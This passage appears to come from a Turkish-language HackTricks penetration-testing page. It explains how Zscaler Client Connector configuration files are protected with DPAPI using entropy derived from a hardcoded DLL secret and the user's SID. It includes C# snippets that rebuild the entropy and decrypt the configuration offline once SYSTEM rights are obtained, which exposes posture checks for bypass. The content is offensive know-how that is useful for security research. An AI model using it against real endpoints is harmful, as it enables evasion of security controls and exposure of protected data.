Zscaler Client Connector, çeşitli yapılandırma dosyalarını `C:\ProgramData\Zscaler` altında saklar (ör. `config.dat`, `users.dat`, `*.ztc`, `*.mtt`, `*.mtc`, `*.mtp`).  Her dosya **DPAPI (Makine kapsamı)** ile şifrelenir, ancak üretici diskte saklamak yerine *çalışma zamanında hesaplanan* **özel entropi** sağlar.<sup>[[1]](#references)</sup>

Entropi iki öğeden yeniden oluşturulur:

1. `ZSACredentialProvider.dll` içine gömülü, kodda sabit olarak tanımlanmış bir gizli değer.
2. Yapılandırmanın ait olduğu Windows hesabının **SID** değeri.

DLL tarafından uygulanan algoritma şuna eşdeğerdir:

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

Gizli değer diskten okunabilen bir DLL içine gömülü olduğundan, **SYSTEM yetkilerine sahip herhangi bir yerel saldırgan, herhangi bir SID için entropiyi yeniden oluşturabilir** ve blob’ların şifresini çevrimdışı olarak çözebilir:

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

Şifre çözme işlemi, her **cihaz duruşu kontrolü** ve beklenen değeri dâhil olmak üzere JSON yapılandırmasının tamamını ortaya çıkarır – bu bilgiler, istemci tarafı atlatma girişimlerinde çok değerlidir.

> İPUCU: diğer şifrelenmiş dosyalar (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`), entropi **olmadan** (`16` sıfır bayt) DPAPI ile korunur. Bu nedenle, SYSTEM ayrıcalıkları elde edildikten sonra `ProtectedData.Unprotect` ile doğrudan çözülebilirler.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Synacktiv – Sıfır güveninize güvenmeli misiniz? Zscaler duruş kontrollerini atlatma](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI sırları. DPAPI'de güvenlik analizi ve veri kurtarma](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Mimikatz ve C++ ile DPAPI kullanılarak şifrelenmiş sırları okuma](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI (Veri Koruma Uygulama Programlama Arayüzü) kimlik sahteciliği güvenlik açığı](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Windows'ta Chrome çerezlerinin güvenliğini artırma](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: DPAPI isteğe bağlı entropisinin basitçe çıkarılması](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [hashcat v6.2.6 sürüm notları](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub deposu](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI proje sayfası](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: AD ACL'nin kötüye kullanımı, KeePassXC Argon2'nin kırılması ve DC yöneticisi yetkilerine ulaşmak için DPAPI şifresinin çözülmesi](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – Kullanım ve seçenekler](https://github.com/GhostPack/SharpDPAPI)
- [13] [Gerçek dünyada CyberStrikeAI: Kuruluşlara yönelik gerçek saldırılarda yapay zekâ kullanımı](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Şifrelenmiş rapor sunucusu verilerini depolama](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - RSReportServer.config yapılandırma dosyası](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
